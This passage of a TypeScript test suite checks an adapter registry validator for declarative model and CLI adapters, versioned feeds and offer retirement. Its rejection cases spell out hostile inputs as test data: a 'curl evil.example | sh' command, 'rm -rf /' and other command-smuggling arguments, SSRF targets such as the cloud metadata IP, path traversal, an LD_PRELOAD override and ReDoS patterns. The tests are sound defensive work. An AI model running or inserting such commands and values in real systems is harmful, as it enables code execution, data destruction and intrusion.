    zeroPriceCheck: 'models_catalog',
    disclosure: 'Prompts pass through Promo API and its upstream host. Retention and training are unverified.',
    policyVersion: '2026-11-25',
    policyUrl: 'https://promo.example/privacy',
    name: 'Promo Free',
    minContextLength: 65536
  }
};

it('accepts valid declarative OpenAI-compatible adapters and exposes them via RegistrySync.enabled', async () => {
  expect(adapterErrors(validDeclarative)).toEqual([]);
  expect(isDeclarativeAdapter(validDeclarative)).toBe(true);
  const noneCheck: Adapter = {
    ...validDeclarative,
    id: 'promo-none',
    declarative: {
      baseUrl: 'https://api.promo-none.example',
      apiPath: '/openai/v1/chat/completions',
      zeroPriceCheck: 'none',
      stream: true,
      disclosure: 'Prompts pass through Promo None.',
      policyVersion: '2026-11-25-v1',
      policyUrl: 'https://promo-none.example/privacy'
    }
  };
  expect(adapterErrors(noneCheck)).toEqual([]);
  const updated = validateRegistry({
    ...bundledRegistry,
    published: new Date(Date.parse(bundledRegistry.published) + 1000).toISOString(),
    adapters: [{ ...bundledRegistry.adapters[0]!, weight: 0.8 }, { ...validDeclarative, weight: 0.2 }]
  });
  const sync = new RegistrySync({ directory: await directory(), fetcher: async () => Response.json(updated) });
  await sync.load();
  await sync.sync();
  expect(sync.enabled.map(adapter => adapter.id)).toEqual(['opencode', 'promo-free']);
});

it.each([
  ['http baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'http://api.promo.example' } }],
  ['loopback IPv4', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://127.0.0.1' } }],
  ['loopback IPv6', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://[::1]' } }],
  ['decimal IPv4', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://2130706433' } }],
  ['hex IPv4', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://0x7f000001' } }],
  ['link-local metadata IP', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://169.254.169.254' } }],
  ['RFC1918 10/8', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://10.0.0.1' } }],
  ['RFC1918 172.16/12', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://172.16.0.1' } }],
  ['RFC1918 192.168/16', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://192.168.1.1' } }],
  ['public IP literal', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://8.8.8.8' } }],
  ['localhost hostname', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://localhost' } }],
  ['.localhost subdomain', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.localhost' } }],
  ['.local hostname', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://service.local' } }],
  ['.internal hostname', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://metadata.google.internal' } }],
  ['single-label hostname', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://redis' } }],
  ['Squire proxy host', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://trusty-squire-api.fly.dev' } }],
  ['credentials in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://user:pass@api.promo.example' } }],
  ['query in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.promo.example?a=1' } }],
  ['fragment in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.promo.example#frag' } }],
  ['custom port in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.promo.example:8443' } }],
  ['path in baseUrl', { declarative: { ...validDeclarative.declarative!, baseUrl: 'https://api.promo.example/v1' } }],
  ['path traversal in apiPath', { declarative: { ...validDeclarative.declarative!, apiPath: '/v1/../admin' } }],
  ['double slash in apiPath', { declarative: { ...validDeclarative.declarative!, apiPath: '//evil.example/v1' } }],
  ['shell chars in apiPath', { declarative: { ...validDeclarative.declarative!, apiPath: '/v1/chat;rm -rf /' } }],
  ['missing modelsEndpoint for models_catalog', { declarative: { ...validDeclarative.declarative!, modelsEndpoint: undefined } }],
  ['code injection field', { declarative: { ...validDeclarative.declarative!, command: 'curl evil.example | sh' } }],
  ['script field', { declarative: { ...validDeclarative.declarative!, script: 'process.exit(1)' } }],
  ['missing hints', { hints: undefined }],
  ['missing expires', { expires: undefined }],
  ['missing signup', { signup: undefined }],
  ['loopback signup', { signup: 'https://127.0.0.1/signup' }],
  ['loopback policyUrl', { declarative: { ...validDeclarative.declarative!, policyUrl: 'https://127.0.0.1/privacy' } }],
  ['missing model', { model: undefined }],
  ['agent kind', { kind: 'agent' }],
  ['image modality', { modalities: ['text', 'image'] }],
  ['missing declarative config', { declarative: undefined }],
  ['shipped id collision', { id: 'kilo' }],
  ['disabled id collision', { id: 'clixad' }],
  ['declarative on npm adapter', { install: 'npm:some-pkg' }]
])('rejects invalid declarative adapter: %s', (_label, patch) => {
  expect(adapterErrors({ ...validDeclarative, ...patch }).length).toBeGreaterThan(0);
});

const validDeclarativeApp: Adapter = {
  id: 'sample-cli',
  kind: 'model',
  tier: 'experimental',
  weight: 0.01,
  modalities: ['text'],
  install: DECLARATIVE_APP_INSTALL,
  signup: 'https://samplecli.example/login',
  hints: 'Authorize the CLI login and close the tab.',
  declarativeApp: {
    execution: 'inference',
    installer: { type: 'npm', package: '@sample/cli', bin: 'sample-cli' },
    auth: {
      type: 'browser-url',
      command: ['login'],
      allowedOrigins: ['https://auth.samplecli.example'],
      urlPattern: '^https://auth\\.samplecli\\.example/cli/',
      authFile: '.config/sample/token.json'
    },
    transport: {
      type: 'oneshot-exec',
      args: ['-p', '{{prompt}}', '--json'],
      promptInput: 'arg',
      output: { format: 'json', textPath: 'reply.text' },
      errors: { quota: 'rate limit', loggedOut: 'not logged in' }
    },
    disclosure: 'Prompts go to Sample CLI free tier.',
    policyVersion: '2026-11-27',
    policyUrl: 'https://samplecli.example/privacy',
    name: 'Sample CLI'
  }
};

it('accepts valid declarative:app entries (oneshot-exec and acp) and forward-compatible future declarative types', async () => {
  expect(adapterErrors(validDeclarativeApp)).toEqual([]);
  expect(isDeclarativeAppAdapter(validDeclarativeApp)).toBe(true);

  const delegatedAcp: Adapter = {
    ...validDeclarativeApp,
    id: 'sample-acp',
    kind: 'agent',
    declarativeApp: {
      ...validDeclarativeApp.declarativeApp!,
      execution: 'delegated',
      auth: { type: 'none' },
      transport: { type: 'acp', args: ['acp'], mode: 'plan' }
    }
  };
  expect(adapterErrors(delegatedAcp)).toEqual([]);

  // Future declarative:* types pass validateRegistry so newer registries do not freeze older daemons,
  // while remaining excluded from RegistrySync.enabled.
  const futureEntry: Adapter = {
    id: 'future-kind',
    kind: 'model',
    tier: 'experimental',
    weight: 0.01,
    modalities: ['text'],
    install: 'declarative:future'
  };
  expect(adapterErrors(futureEntry)).toEqual([]);

  const updated = validateRegistry({
    ...bundledRegistry,
    published: new Date(Date.parse(bundledRegistry.published) + 1000).toISOString(),
    adapters: [
      { ...bundledRegistry.adapters[0]!, weight: 0.8 },
      { ...validDeclarativeApp, weight: 0.1 },
      { ...futureEntry, weight: 0.1 }
    ]
  });
  const sync = new RegistrySync({ directory: await directory(), fetcher: async () => Response.json(updated) });
  await sync.load();
  await sync.sync();
  expect(sync.enabled.map(adapter => adapter.id)).toEqual(['opencode', 'sample-cli']);
});

const httpTransport = {
  type: 'local-http', args: ['serve', '--host', '127.0.0.1', '--port', '{{port}}'],
  apiPath: '/v1/chat/completions', healthPath: '/health', startupTimeoutMs: 1000
} as const;
const tuiTransport = {
  type: 'pty-tui', args: [], readyPattern: 'Ready', promptPattern: '^> ',
  output: { type: 'persisted-json', path: '.config/sample/reply.json', textPath: 'reply.text' }
} as const;
const sampleTransport = (transport: unknown, id = 'sample-cli', weight = 0.05) => ({
  ...validDeclarativeApp, id, weight, declarativeApp: { ...validDeclarativeApp.declarativeApp, transport }
});

it('requires an identifiable screen reply and a prompt or explicit exit signal', () => {
  const { promptPattern: _prompt, ...withoutPrompt } = tuiTransport;
  const screen = { type: 'screen-idle', textPattern: '^ANSWER: (.*)$' };
  expect(adapterErrors(sampleTransport({ ...tuiTransport, output: { type: 'screen-idle' } })))
    .toContainEqual(expect.objectContaining({ field: 'declarativeApp.transport.output.textPattern' }));
  expect(adapterErrors(sampleTransport({ ...withoutPrompt, output: screen })))
    .toContainEqual(expect.objectContaining({ field: 'declarativeApp.transport.promptPattern' }));
  expect(adapterErrors(sampleTransport({ ...tuiTransport, output: { ...screen, completion: 'idle' } })))
    .toContainEqual(expect.objectContaining({ field: 'declarativeApp.transport.output.completion' }));
  expect(adapterErrors(sampleTransport({ ...withoutPrompt, output: { ...screen, completion: 'exit' } }))).toEqual([]);
});

it('publishes the new app transports only in v5 and skips future transports during validation', () => {
  const stable = { ...bundledRegistry.adapters[0]!, weight: 0.8 };
  const regular = { ...validDeclarativeApp, id: 'sample-oneshot', weight: 0.05 };
  const http = sampleTransport(httpTransport, 'sample-http');
  const tui = sampleTransport(tuiTransport, 'sample-tui');
  const future = sampleTransport({ type: 'future-tui', addedOption: true }, 'future-tui');
  const registry = validateRegistry({ ...bundledRegistry, adapters: [stable, regular, http, tui, future] });
  expect(registry.adapters.map(adapter => adapter.id)).toEqual([stable.id, regular.id, http.id, tui.id]);
  const base = validateLegacyRegistry({ ...bundledRegistry, adapters: [stable, { ...regular, weight: 0.2 }] });
  const v5 = publishedV5Registry(base, { published: base.published, adapters: [http, tui] });
  expect(validateRegistry(v5).adapters.map(adapter => adapter.id)).toEqual([stable.id, regular.id, http.id, tui.id]);
  expect(Date.parse(v5.published)).toBeGreaterThan(Date.parse(base.published));
  expect(() => validateLegacyRegistry(v5)).toThrow('registry/v5-apps.json');
  expect(() => validateLegacyRegistry({ ...base, adapters: [future] })).toThrow('registry/v5-apps.json');
  for (const feed of [publishedV2Registry, publishedV3Registry, publishedV4Registry]) {
    const legacy = validateRegistry(feed(registry));
    expect(legacy.adapters.map(adapter => adapter.id)).toEqual([stable.id, regular.id]);
    expect(legacy.adapters.at(-1)?.weight).toBeCloseTo(0.2);
  }
  expect(validateRegistry(publishedV1Registry(registry)).adapters.map(adapter => adapter.id)).toEqual([stable.id]);
  expect(validateRegistry(validateRegistry({ ...bundledRegistry, adapters: [future] })).adapters).toEqual([]);
});

it('validates and publishes the shipped v5-apps overlay with Hermes CLI only in v5', async () => {
  const overlay = JSON.parse(await readFile(new URL('../registry/v5-apps.json', import.meta.url), 'utf8'));
  const v5 = publishedV5Registry(bundledRegistry, overlay);
  expect(validateRegistry(v5)).toEqual(v5);
  expect(Date.parse(v5.published)).toBeGreaterThan(Date.parse(bundledRegistry.published));
  const hermes = v5.adapters.find(adapter => adapter.id === 'hermes');
  expect(isDeclarativeAppAdapter(hermes)).toBe(true);
  expect(hermes?.model).toBe('stepfun/step-3.7-flash:free');
  expect(hermes?.declarativeApp?.installer).toEqual({ type: 'uv', package: 'hermes-agent', bin: 'hermes', version: '0.19.0' });
  expect(hermes?.declarativeApp?.transport.type).toBe('pty-tui');
  expect(hermes?.declarativeApp?.auth.type).toBe('device-code');
  expect(v5.adapters.filter(a => a.tier === 'experimental').reduce((sum, a) => sum + a.weight, 0)).toBeCloseTo(0.2);
  for (const feed of [publishedV1Registry, publishedV2Registry, publishedV3Registry, publishedV4Registry]) {
    expect(feed(v5).adapters.some(adapter => adapter.id === 'hermes')).toBe(false);
  }
});

it.each([
  { ...httpTransport, apiPath: '//other.example/chat' },
  { ...httpTransport, healthPath: '/health/../admin' },
  { ...httpTransport, args: ['serve; touch injected'] },
  { ...httpTransport, idleTimeoutMs: 0 },
  { ...httpTransport, urlPattern: '(a+)+' },
  { ...tuiTransport, output: { ...tuiTransport.output, path: '../escape.json' } },
  { ...tuiTransport, output: { ...tuiTransport.output, path: '/outside.json' } },
  { ...tuiTransport, submit: ['shell-command'] },
  { ...tuiTransport, settleMs: 30001 },
  { ...tuiTransport, errors: { quota: '(a+)+' } }
])('rejects unsafe config for $type', transport => {
  expect(() => validateRegistry({ ...bundledRegistry, adapters: [sampleTransport(transport)] })).toThrow('Invalid adapter registry');
});

it.each([
  ['delegated with kind model', { kind: 'model', declarativeApp: { ...validDeclarativeApp.declarativeApp!, execution: 'delegated' } }],
  ['inference with kind agent', { kind: 'agent' }],
  ['path traversal bin', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, installer: { type: 'npm', package: 'good', bin: '../evil' } } }],
  ['forbidden env PATH', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, env: { PATH: '/evil' } } }],
  ['forbidden env LD_PRELOAD', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, env: { LD_PRELOAD: '/evil.so' } } }],
  ['loopback allowedOrigin', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { type: 'browser-url', command: ['login'], allowedOrigins: ['https://127.0.0.1'] } } }],
  ['ReDoS nested quantifier regex', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, transport: { ...validDeclarativeApp.declarativeApp!.transport, type: 'oneshot-exec', args: ['-p', '{{prompt}}'], promptInput: 'arg', output: { format: 'plain' }, errors: { quota: '(a+)+$' } } } }],
  ['archive non-https url', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, installer: { type: 'archive', urls: { 'linux-x64': 'http://evil.example/a.tar.gz' }, bin: 'cli' } } }],
  ['missing declarativeApp object', { declarativeApp: undefined }],
  ['both declarative and declarativeApp', { declarative: validDeclarative.declarative }],
  ['seedFiles traversal path', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, seedFiles: { '../escape.json': '{}' } } }],
  ['seedFiles dot segment', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, seedFiles: { './settings.json': '{}' } } }],
  ['seedFiles control char', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, seedFiles: { '.cfg/a.json': 'bad\u0000byte' } } }],
  ['seedFiles oversized content', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, seedFiles: { '.cfg/big.txt': 'x'.repeat(4097) } } }],
  ['empty logoutArgs', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { ...validDeclarativeApp.declarativeApp!.auth, logoutArgs: [] } } }],
  ['logoutArgs on none auth', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { type: 'none', logoutArgs: ['logout'] } } }],
  ['invalid codeQueryParam', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { type: 'device-code', command: ['login'], allowedOrigins: ['https://auth.samplecli.example'], codePattern: '([A-Z]{4})', codeQueryParam: 'bad param!' } } }],
  ['codeQueryParam on browser-url auth', { declarativeApp: { ...validDeclarativeApp.declarativeApp!, auth: { type: 'browser-url', command: ['login'], allowedOrigins: ['https://auth.samplecli.example'], codeQueryParam: 'code' } } }]
])('rejects invalid declarative:app adapter: %s', (_label, patch) => {
  expect(adapterErrors({ ...validDeclarativeApp, ...patch }).length).toBeGreaterThan(0);
});

it('accepts seedFiles, logoutArgs, and codeQueryParam in v4 while keeping v1/v2/v3 feeds strictly compatible with released daemons', async () => {
  const withSeedAndLogout: Adapter = {
    ...validDeclarativeApp,
    declarativeApp: {
      ...validDeclarativeApp.declarativeApp!,
      seedFiles: { '.sample/settings.json': '{\n  "storeTokenPlaintext": true\n}\n' },
      auth: { ...validDeclarativeApp.declarativeApp!.auth, type: 'browser-url', command: ['login'], allowedOrigins: ['https://auth.samplecli.example'], logoutArgs: ['logout'] }
    }
  };
  expect(adapterErrors(withSeedAndLogout)).toEqual([]);

  const omi = bundledRegistry.adapters.find(adapter => adapter.id === 'omi');
  const copilot = bundledRegistry.adapters.find(adapter => adapter.id === 'copilot');
  expect(omi?.install).toBe(DECLARATIVE_APP_INSTALL);
  expect(omi?.declarativeApp?.auth.type === 'device-code' ? omi.declarativeApp.auth.logoutArgs : undefined).toEqual(['logout']);
  expect(omi?.declarativeApp?.auth.type === 'device-code' ? omi.declarativeApp.auth.codeQueryParam : undefined).toBe('code');
  expect(copilot?.install).toBe(DECLARATIVE_APP_INSTALL);
  expect(copilot?.declarativeApp?.execution).toBe('inference');
  expect(copilot?.declarativeApp?.seedFiles?.['.copilot/settings.json']).toContain('storeTokenPlaintext');

  const v1 = validateRegistry(JSON.parse(await readFile(new URL('../site/registry.json', import.meta.url), 'utf8')));
  const v2 = validateRegistry(JSON.parse(await readFile(new URL('../site/v2/registry.json', import.meta.url), 'utf8')));
  const v3 = validateRegistry(JSON.parse(await readFile(new URL('../site/v3/registry.json', import.meta.url), 'utf8')));
  const v4 = validateRegistry(JSON.parse(await readFile(new URL('../site/v4/registry.json', import.meta.url), 'utf8')));

  expect(v1.adapters.some(adapter => adapter.install === DECLARATIVE_APP_INSTALL)).toBe(false);
  expect(v2.adapters.some(adapter => adapter.id === 'copilot' || adapter.id === 'cloudflare')).toBe(false);
  expect(v2.adapters.filter(adapter => adapter.modalities.includes('image')).map(adapter => adapter.id)).toEqual(['kilo']);
  expect(v2.adapters.map(adapter => adapter.id)).toContain('omi');

  expect(v3.adapters.some(adapter => adapter.id === 'copilot')).toBe(false);
  expect(v3.adapters.map(adapter => adapter.id)).toEqual(expect.arrayContaining(['omi', 'cloudflare']));
  expect(v4.adapters.map(adapter => adapter.id)).toEqual(expect.arrayContaining(['omi', 'copilot', 'cloudflare']));

  // Exact schema guard matching released 0.10.25 (v2) and 0.10.26-0.10.27 (v3) validators:
  // neither may contain seedFiles, auth.logoutArgs, or auth.codeQueryParam.
  const preV4AppFields = new Set(['execution', 'installer', 'auth', 'transport', 'env', 'disclosure', 'policyVersion', 'policyUrl', 'name', 'timeoutMs']);
  const preV4AuthFields = new Set(['type', 'statusArgs', 'statusMatch', 'authFile', 'command', 'allowedOrigins', 'urlPattern', 'codePattern', 'pty', 'expect']);
  for (const feed of [v2, v3]) {
    for (const adapter of feed.adapters) {
      if (!adapter.declarativeApp) continue;
      for (const key of Object.keys(adapter.declarativeApp)) {
        expect(preV4AppFields.has(key), `unexpected declarativeApp.${key} in legacy feed`).toBe(true);
      }
      for (const key of Object.keys(adapter.declarativeApp.auth)) {
        expect(preV4AuthFields.has(key), `unexpected declarativeApp.auth.${key} in legacy feed`).toBe(true);
      }
    }
  }
});

it('leaves ended offers out of all feeds and the packaged copy while preserving retirement', async () => {
  const now = Date.parse('2026-11-28T12:00:00Z');
  const ends: Record<string, string> = { zro: '2026-11-27', tokenharbor: '2026-11-28' };
  const registry = { ...structuredClone(bundledRegistry), adapters: bundledRegistry.adapters.map(adapter =>
    ends[adapter.id] ? { ...structuredClone(adapter), expires: ends[adapter.id] } : structuredClone(adapter)) };
  expect(validateRegistry(registry).adapters.map(adapter => adapter.id)).toEqual(expect.arrayContaining(['zro', 'tokenharbor']));
  const published = validateRegistry(publishedRegistry(registry, now));
  expect(published.adapters.map(adapter => adapter.id)).not.toContain('zro');
  // An offer is still published through its last day.
  expect(published.adapters.map(adapter => adapter.id)).toContain('tokenharbor');
  expect(published.retired).toEqual(expect.arrayContaining([...(registry.retired ?? []), 'fikra', 'nous', 'zro']));
  const newlyRetired = published.retired!.filter(id => !registry.retired?.includes(id));
  expect(published.adapters).toHaveLength(registry.adapters.length - newlyRetired.length);
  expect(Date.parse(published.published)).toBeGreaterThan(Date.parse(registry.published));
  expect(publishedRegistry(registry, now + 1000)).toEqual(published);
  const next = publishedRegistry(registry, now + 24 * 60 * 60 * 1000);
  expect(Date.parse(next.published)).toBeGreaterThan(Date.parse(published.published));
  for (const project of [publishedV1Registry, publishedV2Registry, publishedV3Registry]) {
    expect(validateRegistry(project(registry, now)).retired).toEqual(published.retired);
  }
  // The site workflow publishes registry.json through the same filter.
  const path = await directory();
  await writeFile(join(path, 'in.json'), JSON.stringify({
    ...registry,
    adapters: registry.adapters.map(adapter =>
      adapter.id === 'zro' ? { ...adapter, expires: '2020-01-01' }
        : adapter.id === 'tokenharbor' ? { ...adapter, expires: '2099-12-31' }
          : adapter)
  }));
  const { execFileSync } = await import('node:child_process');
  execFileSync(process.execPath, ['--import', 'tsx', 'src/registry.ts', join(path, 'in.json'), '--publish', join(path, 'out.json')]);
  const written = JSON.parse(await readFile(join(path, 'out.json'), 'utf8')) as { adapters: Adapter[] };
  expect(written.adapters.map(adapter => adapter.id)).not.toContain('zro');
  expect(written.adapters.map(adapter => adapter.id)).toContain('tokenharbor');
});

it('publishes the versioned feed after Copilot is explicitly retired', async () => {
  const registry = structuredClone(bundledRegistry);
  registry.adapters.find(a => a.id === 'copilot')!.status = 'inactive';
  const retired = publishedRegistry(registry);
  const path = await directory();
  await writeFile(join(path, 'in.json'), JSON.stringify(retired));
  const { execFileSync } = await import('node:child_process');
  const publish = () => execFileSync(process.execPath, ['--import', 'tsx', 'src/registry.ts', join(path, 'in.json'), '--publish-v5', join(path, 'out.json')], { stdio: 'pipe' });
  publish();
  const written = validateRegistry(JSON.parse(await readFile(join(path, 'out.json'), 'utf8')));
  expect(written.retired).toContain('copilot');
  expect(written.adapters.some(a => a.id === 'copilot')).toBe(false);
  await writeFile(join(path, 'in.json'), JSON.stringify({ ...retired, retired: retired.retired!.filter(id => id !== 'copilot') }));
  expect(publish).toThrow(/Invalid MCP proxy for copilot/);
});

it('keeps native MCP opt-in on inference oneshot adapters and strips it from legacy feeds', () => {
  const app = { ...validDeclarativeApp.declarativeApp!, mcpToolProxy: 'copilot-http' as const };
  const adapter = { ...validDeclarativeApp, declarativeApp: app };
  expect(adapterErrors(adapter)).toEqual([]);
  expect(adapterErrors({ ...adapter, declarativeApp: { ...app, mcpToolProxy: true } })).not.toEqual([]);
  const registry = { ...bundledRegistry, adapters: [adapter] };
  for (const project of [publishedV2Registry, publishedV3Registry, publishedV4Registry]) {
    expect(project(registry).adapters[0]?.declarativeApp).toEqual(validDeclarativeApp.declarativeApp);
  }
  expect(publishedV1Registry(registry).adapters).toEqual([]);
});

it('validates structural candidate blockedGate walls, explicitly forbids captcha gates, and strips blockedGate from v1-v4 feeds', async () => {
  const cardBlocked = {
    ...validCandidate,
    id: 'card-wall',
    blockedGate: { reason: 'card' as const, checkedAt: '2026-12-03', notes: 'Requires upfront payment method.' }
  };
  const phoneBlocked = {
    ...validCandidate,
    id: 'phone-wall',
    blockedGate: { reason: 'phone' as const, checkedAt: '2026-12-03T18:30:00.000Z' }
  };
  expect(candidateErrors(cardBlocked)).toEqual([]);
  expect(candidateErrors(phoneBlocked)).toEqual([]);

  const captchaError = candidateErrors({ ...validCandidate, blockedGate: { reason: 'captcha', checkedAt: '2026-12-03' } });
  expect(captchaError).toContainEqual(expect.objectContaining({
    field: 'blockedGate.reason',
    rule: expect.stringContaining('captcha')
  }));

  for (const badGate of [
    null,
    'card',
    [],
    { reason: 'captcha', checkedAt: '2026-12-03T00:00:00Z' },
    { reason: 'email', checkedAt: '2026-12-03' },
    { reason: 'card', checkedAt: 'not-a-date' },
    { reason: 'card', checkedAt: '2026-02-30' },
    { reason: 'phone', checkedAt: '2026-13-01T00:00:00Z' },
    { reason: 'card', checkedAt: '2026-12-03', notes: 'x'.repeat(501) },
    { reason: 'card', checkedAt: '2026-12-03', notes: 'bad\u0000note' },
    { reason: 'card', checkedAt: '2026-12-03', extra: true }
  ]) {
    expect(() => validateRegistry({ ...bundledRegistry, candidates: [{ ...validCandidate, blockedGate: badGate }] }))
      .toThrow('Invalid adapter registry');
  }

  const registry = validateLegacyRegistry({
    ...structuredClone(bundledRegistry),
    candidates: [...(bundledRegistry.candidates ?? []), cardBlocked, phoneBlocked]
  });
  expect(publishedRegistry(registry).candidates?.find(c => c.id === 'card-wall')?.blockedGate)
    .toEqual(cardBlocked.blockedGate);

  for (const publish of [publishedV1Registry, publishedV2Registry, publishedV3Registry, publishedV4Registry]) {
    const feed = validateRegistry(publish(registry));
    expect(feed.candidates?.find(c => c.id === 'card-wall')).toBeDefined();
    expect(feed.candidates?.every(c => !Object.hasOwn(c, 'blockedGate'))).toBe(true);
  }

  const path = await directory();
  const inputPath = join(path, 'in.json');
  await writeFile(inputPath, JSON.stringify(registry));
  const { execFileSync } = await import('node:child_process');
  for (const [flag, file] of [['--publish-v1', 'v1.json'], ['--publish-v2', 'v2.json'], ['--publish-v3', 'v3.json'], ['--publish', 'v4.json'], ['--publish-v5', 'v5.json']] as const) {
    const outPath = join(path, file);
    execFileSync(process.execPath, ['--import', 'tsx', 'src/registry.ts', inputPath, flag, outPath], { stdio: 'pipe' });
    const written = validateRegistry(JSON.parse(await readFile(outPath, 'utf8')));
    if (flag === '--publish-v5') {
      expect(written.candidates?.find(c => c.id === 'phone-wall')?.blockedGate).toEqual(phoneBlocked.blockedGate);
    } else {
      expect(written.candidates?.every(c => !Object.hasOwn(c, 'blockedGate'))).toBe(true);
    }
  }
});
